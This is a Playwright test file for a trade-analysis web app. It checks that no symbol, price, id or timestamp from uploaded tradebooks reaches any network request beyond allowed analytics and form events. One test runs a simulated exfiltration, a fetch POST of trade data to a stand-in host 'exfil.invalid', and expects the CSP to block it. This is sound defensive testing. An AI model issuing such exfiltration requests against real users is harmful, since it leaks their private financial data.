// PRIVACY GUARD: upload real-shaped tradebooks and prove that no network request (URL or body)
// carries any symbol, price, trade id, order id or timestamp from the file, that the page only
// talks to itself and the analytics host, and that analytics only sends the allowed events.
import { readdirSync, readFileSync } from "node:fs";
import { join } from "node:path";
import { expect, test, type Page, type Request } from "@playwright/test";

const FIXTURES = join(process.cwd(), "fixtures/synthetic");
const ANALYTICS_ORIGIN = "https://plausible.io";
// Must match NEXT_PUBLIC_FEEDBACK_ENDPOINT in the test:e2e script.
const FEEDBACK_ORIGIN = "https://formspree.io";
const LEAK_IDS = [
  "revenge",
  "bad_hours",
  "expiry_otm",
  "holding_losers",
  "overtrading",
  "charges_drag",
];
const REF = /^[a-z0-9_-]{1,32}$/;
const ALLOWED_EVENTS: Record<string, Record<string, RegExp>> = {
  pageview: {},
  feedback_submitted: { rating: /^(yes|partly|wrong)$/ },
  feature_requested: {
    feature: /^(auto_sync|monthly_comparison|tax_report|whatsapp_alerts|other_brokers)$/,
  },
  updates_signup: { channel: /^(email|whatsapp)$/ },
  upload_started: { source: /^(file|demo)$/ },
  upload_failed: { reason: /^[a-z_]+$/ },
  report_viewed: { trips: /^(0|1-9|10-50|51-200|201-1000|1000\+)$/ },
  card_generated: { size: /^(portrait|story)$/, amounts: /^(hidden|shown)$/ },
  card_shared: {},
  language_toggled: { to: /^(hi|en)$/ },
  pro_interest: { lang: /^(hi|en)$/ },
};

/** Every identifying value in a tradebook CSV: symbols, ids, prices (as written and in paise), times. */
function sensitiveTokens(csvText: string): string[] {
  const [header, ...rows] = csvText.trim().split(/\r?\n/);
  const cols = header!.split(",").map((h) => h.trim().toLowerCase());
  const tokens = new Set<string>();
  for (const row of rows) {
    const cells = row.split(",");
    cols.forEach((c, i) => {
      const v = (cells[i] ?? "").trim();
      if (!v) return;
      if (["symbol", "trade_id", "order_id", "order_execution_time", "isin"].includes(c))
        tokens.add(v);
      if (c === "price" && /^\d+(\.\d+)?$/.test(v)) {
        tokens.add(v);
        const paise = Math.round(Number(v) * 100);
        if (paise >= 1000) tokens.add(String(paise));
      }
    });
  }
  // Short numbers would match unrelated text (chunk hashes); keep tokens with 4+ chars.
  return [...tokens].filter((t) => t.length >= 4);
}

/** Numeric tokens must not be part of a longer number; others are plain substrings. */
function contains(haystack: string, token: string): boolean {
  if (!/^[\d.:]+$/.test(token)) return haystack.includes(token);
  const esc = token.replace(/[.*+?^${}()|[\]\\]/g, "\\$&");
  return new RegExp(`(?<![\\d.])${esc}(?![\\d])`).test(haystack);
}

type Captured = { url: string; method: string; body: string };

async function capture(page: Page) {
  const requests: Captured[] = [];
  const events: { name: string; props: Record<string, string> }[] = [];
  const forms: Record<string, unknown>[] = [];
  const record = (r: Request) => {
    const url = r.url();
    if (url.startsWith("data:") || url.startsWith("blob:")) return; // never leave the device
    requests.push({ url, method: r.method(), body: r.postDataBuffer()?.toString("utf8") ?? "" });
  };
  page.on("request", record);
  // Stand in for Plausible so nothing really leaves the machine during the test.
  await page.route(`${ANALYTICS_ORIGIN}/**`, async (route) => {
    const body = route.request().postData() ?? "";
    events.push(JSON.parse(body));
    await route.fulfill({ status: 202, body: "ok" });
  });
  // Stand in for Formspree too.
  await page.route(`${FEEDBACK_ORIGIN}/**`, async (route) => {
    forms.push(JSON.parse(route.request().postData() ?? "{}"));
    await route.fulfill({ status: 200, contentType: "application/json", body: '{"ok":true}' });
  });
  return { requests, events, forms };
}

function findViolations(
  requests: Captured[],
  events: { name: string; props: Record<string, string> }[],
  tokens: string[],
  baseURL: string,
): string[] {
  // Collect every violation with plain code, then assert once (hundreds of thousands of
  // individual expect() calls would bog down the test runner).
  const own = new URL(baseURL).origin;
  const violations: string[] = [];
  for (const r of requests) {
    const origin = new URL(r.url).origin;
    if (![own, ANALYTICS_ORIGIN, FEEDBACK_ORIGIN].includes(origin))
      violations.push(`unexpected host: ${r.url}`);
    for (const t of tokens) {
      if (contains(r.url, t)) violations.push(`URL leaks "${t}": ${r.url}`);
      if (r.body && contains(r.body, t)) violations.push(`body leaks "${t}" to ${r.url}`);
    }
    // Only reads from our own static site (HEAD = Next link prefetch), never an upload.
    if (origin === own && !["GET", "HEAD"].includes(r.method))
      violations.push(`${r.method} to own site: ${r.url}`);
    if (origin === own && r.body) violations.push(`body sent to own site: ${r.url}`);
  }
  for (const e of events) {
    const allowed = ALLOWED_EVENTS[e.name];
    if (!allowed) {
      violations.push(`unexpected analytics event ${e.name}`);
      continue;
    }
    for (const [k, v] of Object.entries(e.props))
      if (!(k === "ref" ? REF : allowed[k])?.test(v))
        violations.push(`unexpected analytics prop ${e.name}.${k}=${v}`);
  }
  return violations;
}

function assertClean(...args: Parameters<typeof findViolations>) {
  expect(args[0].length).toBeGreaterThan(0);
  expect(findViolations(...args)).toEqual([]);
}

test("full demo-month flow sends no trade data anywhere", async ({ page, baseURL }) => {
  const fixture = readFileSync(join(FIXTURES, "demo_month.csv"), "utf8");
  const tokens = sensitiveTokens(fixture);
  expect(tokens.length).toBeGreaterThan(500);
  const { requests, events, forms } = await capture(page);

  await page.goto("/?ref=tg_group1");
  await page.setInputFiles('input[type="file"]', join(FIXTURES, "demo_month.csv"));
  await expect(page.getByTestId("report")).toBeVisible({ timeout: 30_000 });

  // Touch everything that could plausibly phone home.
  await page
    .getByRole("button", { name: /Dekho kaunse \d+ trades/ })
    .first()
    .click();
  await page.getByText(/Saare \d+ round trips dekho/).click();
  const card = page.getByTestId("share-card");
  await card.scrollIntoViewIfNeeded();
  for (const hidden of [true, false]) {
    const toggle = card.getByRole("switch");
    if ((await toggle.getAttribute("aria-checked")) !== String(hidden)) await toggle.click();
    for (const size of ["Post 4:5", "Story 9:16"]) {
      await card.getByRole("button", { name: size }).click();
      const dl = page.waitForEvent("download");
      await card.getByRole("button", { name: "Download", exact: true }).click();
      await dl;
    }
  }
  // Headless Chromium has no share sheet, so Share falls back to a download.
  const shareDl = page.waitForEvent("download", { timeout: 15_000 }).catch(() => null);
  await card.getByRole("button", { name: "Share", exact: true }).click();
  await shareDl;
  await card.getByRole("button", { name: /Link copy karo/ }).click();

  // Beta feedback: rating + free text, two feature chips, update sign-up.
  const beta = page.getByTestId("beta");
  await beta.scrollIntoViewIfNeeded();
  await beta.getByRole("button", { name: "Thoda sahi" }).click();
  const feedbackText = "Revenge wala leak bilkul sahi laga, charges wala thoda zyada lagta hai.";
  await beta.getByLabel("Kuch aur batana hai? (optional)").fill(feedbackText);
  await beta.getByRole("button", { name: "Bhejo", exact: true }).click();
  await expect(beta.getByText("Shukriya! Aapka feedback mil gaya.")).toBeVisible();
  await beta.getByRole("button", { name: "Monthly comparison" }).click();
  await beta.getByRole("button", { name: "WhatsApp alerts" }).click();
  await beta.getByLabel("WhatsApp number ya email").fill("Beta.Tester@example.com");
  await beta.getByRole("checkbox").check();
  await beta.getByRole("button", { name: "Update bhejo", exact: true }).click();
  await expect(beta.getByText("Ho gaya! Updates aate rahenge.")).toBeVisible();

  // Pro interest: a double-click must still send only once, and only { type, ref, lang, ts }.
  const pro = page.locator("section#pro");
  await pro.scrollIntoViewIfNeeded();
  await pro.getByRole("button", { name: "Main interested hoon" }).dblclick();
  await expect(pro.getByRole("status").filter({ hasText: "✓ Aap list mein ho" })).toBeVisible();

  await page.getByRole("button", { name: "English" }).click();
  await expect(page.getByRole("heading", { name: "Where it leaked" })).toBeVisible();
  await page.waitForTimeout(1500); // let keepalive beacons go out

  assertClean(requests, events, tokens, baseURL!);
  const names = new Set(events.map((e) => e.name));
  for (const n of ["upload_started", "report_viewed", "card_generated", "language_toggled"])
    expect(names, `expected analytics event ${n}`).toContain(n);
  expect(events.find((e) => e.name === "report_viewed")!.props).toEqual({
    trips: "51-200",
    ref: "tg_group1",
  });

  // ?ref= reaches every analytics event (and survives into later events via sessionStorage).
  expect(events.length).toBeGreaterThan(5);
  for (const e of events) expect(e.props.ref, `${e.name} has ref`).toBe("tg_group1");
  for (const n of ["pageview", "feedback_submitted", "updates_signup"])
    expect(names, `expected analytics event ${n}`).toContain(n);
  expect(events.filter((e) => e.name === "feature_requested").map((e) => e.props.feature)).toEqual([
    "monthly_comparison",
    "whatsapp_alerts",
  ]);
  expect(events.find((e) => e.name === "updates_signup")!.props.channel).toBe("email");

  // Form backend got exactly three submissions with exactly the agreed fields.
  expect(forms).toHaveLength(3);
  const [feedback, updates, proInterest] = forms as [
    Record<string, unknown>,
    Record<string, unknown>,
    Record<string, unknown>,
  ];
  expect(Object.keys(proInterest).sort()).toEqual(["lang", "ref", "ts", "type"]);
  expect(proInterest).toMatchObject({ type: "pro_interest", lang: "hi", ref: "tg_group1" });
  expect(Number.isNaN(Date.parse(String(proInterest.ts)))).toBe(false);
  expect(events.filter((e) => e.name === "pro_interest")).toEqual([
    {
      name: "pro_interest",
      domain: expect.any(String),
      url: expect.any(String),
      props: { lang: "hi", ref: "tg_group1" },
    },
  ]);
  expect(Object.keys(feedback).sort()).toEqual(["form", "lang", "leaks", "rating", "ref", "text"]);
  expect(feedback).toMatchObject({
    form: "feedback",
    rating: "partly",
    text: feedbackText,
    lang: "hi",
    ref: "tg_group1",
  });
  expect((feedback.leaks as string[]).every((id) => LEAK_IDS.includes(id))).toBe(true);
  expect((feedback.leaks as string[]).length).toBe(6); // demo month shows all six leaks
  expect(updates).toEqual({
    form: "updates",
    channel: "email",
    contact: "beta.tester@example.com",
    consent: true,
    lang: "hi",
    ref: "tg_group1",
  });
  // The contact never travels with report data, and feedback never carries a contact.
  expect(JSON.stringify(updates)).not.toMatch(/leaks|rating|revenge/);
  expect(JSON.stringify(feedback)).not.toContain("example.com");
});

test("every synthetic fixture (good, bad, wrong format) sends no trade data", async ({
  page,
  baseURL,
}) => {
  const files = readdirSync(FIXTURES).filter((f) => f.endsWith(".csv"));
  const { requests, events } = await capture(page);
  const tokens = files.flatMap((f) => sensitiveTokens(readFileSync(join(FIXTURES, f), "utf8")));

  for (const f of files) {
    await page.goto("/");
    await page.setInputFiles('input[type="file"]', join(FIXTURES, f));
    await expect(page.getByTestId("report").or(page.getByTestId("problem"))).toBeVisible({
      timeout: 30_000,
    });
    await page.waitForTimeout(800);
  }
  assertClean(requests, events, tokens, baseURL!);
  expect(events.some((e) => e.name === "upload_failed")).toBe(true); // the P&L report fixture
});

test("demo button loads the synthetic tradebook", async ({ page, baseURL }) => {
  const { requests, events } = await capture(page);
  await page.goto("/");
  await page.getByRole("button", { name: "Demo dekho" }).click();
  await expect(page.getByTestId("report")).toBeVisible({ timeout: 30_000 });
  const tokens = sensitiveTokens(readFileSync(join(FIXTURES, "demo_month.csv"), "utf8"));
  // The demo CSV itself is fetched (GET, no body) from our own site; nothing else may carry it.
  assertClean(
    requests.filter((r) => !r.url.endsWith("/demo/demo_month.csv")),
    events,
    tokens,
    baseURL!,
  );
  expect(events.find((e) => e.name === "upload_started")!.props).toEqual({
    source: "demo",
    ref: "none",
  });
});

test("CSP blocks requests to any other host", async ({ page }) => {
  const { requests } = await capture(page);
  await page.goto("/");
  const csp = await page
    .locator('meta[http-equiv="Content-Security-Policy"]')
    .getAttribute("content");
  expect(csp).toMatch(/connect-src 'self' https:\/\/plausible\.io https:\/\/formspree\.io;/);
  expect(csp).not.toMatch(/unsafe-eval/);
  // Simulated exfiltration attempt: must be refused by the browser before any network I/O.
  const outcome = await page.evaluate(() =>
    fetch("https://exfil.invalid/collect", { method: "POST", body: "NIFTY25N1125450PE" }).then(
      () => "sent",
      () => "blocked",
    ),
  );
  expect(outcome).toBe("blocked");
  expect(requests.some((r) => r.url.includes("exfil.invalid"))).toBe(false);
});

test("control: the checker does catch a leak", async ({ page, baseURL }) => {
  const tokens = sensitiveTokens(readFileSync(join(FIXTURES, "demo_month.csv"), "utf8"));
  const { requests, events } = await capture(page);
  await page.goto("/");
  // Deliberately leak a symbol and a price to our own site (allowed host, but carrying trade data).
  await page.evaluate(() => fetch("/?s=NIFTY25N1125450PE&p=140.85").catch(() => null));
  const v = findViolations(requests, events, tokens, baseURL!);
  expect(v.some((x) => x.includes("NIFTY25N1125450PE"))).toBe(true);
  expect(v.some((x) => x.includes('"140.85"'))).toBe(true);
});
